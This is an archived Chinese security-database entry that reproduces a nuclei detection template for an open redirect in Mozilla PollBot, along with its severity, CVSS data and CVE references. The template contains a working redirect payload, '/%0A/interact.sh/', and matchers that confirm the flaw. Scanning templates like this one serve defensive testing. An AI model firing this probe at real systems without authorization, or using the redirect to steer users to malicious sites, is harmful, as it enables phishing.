---
title: 'pollbot-redirect: Mozilla Pollbot - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Mozilla Pollbot
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pollbot-redirect.yaml
biupoc_url: https://poc.biu.life/ti/RsMbPzknfGQg4qclMhY2TwmP5AHEHZNsAUFi4HeyoTVRaab8SzU-I-9nfDGe9r7_MnKp0xbb9yx7YEeZgo27bA
references:
- https://github.com/mozilla/PollBot/security/advisories/GHSA-vg27-hr3v-3cqv
- https://bugzilla.mozilla.org/show_bug.cgi?id=1753838
- https://bugzilla.mozilla.org/show_bug.cgi?id=1694684
- https://github.com/mozilla/PollBot/security/advisories/GHSA-jhgx-wmq8-jc24
- https://nvd.nist.gov/vuln/detail/CVE-2022-0637
- https://nvd.nist.gov/vuln/detail/CVE-2021-21354
- https://www.cve.org/CVERecord?id=CVE-2022-0637
- https://inthewild.io/vuln/CVE-2022-0637
---

# pollbot-redirect: Mozilla Pollbot - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RsMbPzknfGQg4qclMhY2TwmP5AHEHZNsAUFi4HeyoTVRaab8SzU-I-9nfDGe9r7_MnKp0xbb9yx7YEeZgo27bA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Mozilla Pollbot
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Mozilla Pollbot contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: pollbot-redirect

info:
  name: Mozilla Pollbot - Open Redirect
  author: Evan Rubinstien
  severity: medium
  description: Mozilla Pollbot contains an open redirect vulnerability. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://bugzilla.mozilla.org/show_bug.cgi?id=1753838
    - https://github.com/mozilla/PollBot
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  metadata:
    max-request: 1
  tags: redirect,mozilla,pollbot,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/%0A/interact.sh/'

    matchers-condition: and
    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?:\/\/|\/\/|\/\\\\|\/\\)(?:[a-zA-Z0-9\-_\.@]*)interact\.sh\/?(\/|[^.].*)?$' # https://regex101.com/r/L403F0/1

      - type: status
        status:
          - 301
# digest: 4b0a004830460221008829e4393787cd68e62dda5d75ff738fd3ba8e59d49cbb160602cab3863523bc022100c6260e6785fa38ad59a2a014f25eff31b62f9f73cded38ab707a4d78017c8191:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pollbot-redirect-mozilla-pollbot-open-redirect.yaml`](../../pocs/2025/2025_pollbot-redirect-mozilla-pollbot-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pollbot-redirect.yaml
- https://github.com/mozilla/PollBot/security/advisories/GHSA-vg27-hr3v-3cqv
- https://bugzilla.mozilla.org/show_bug.cgi?id=1753838
- https://bugzilla.mozilla.org/show_bug.cgi?id=1694684
- https://github.com/mozilla/PollBot/security/advisories/GHSA-jhgx-wmq8-jc24
- https://nvd.nist.gov/vuln/detail/CVE-2022-0637
- https://nvd.nist.gov/vuln/detail/CVE-2021-21354
- https://www.cve.org/CVERecord?id=CVE-2022-0637
- https://inthewild.io/vuln/CVE-2022-0637
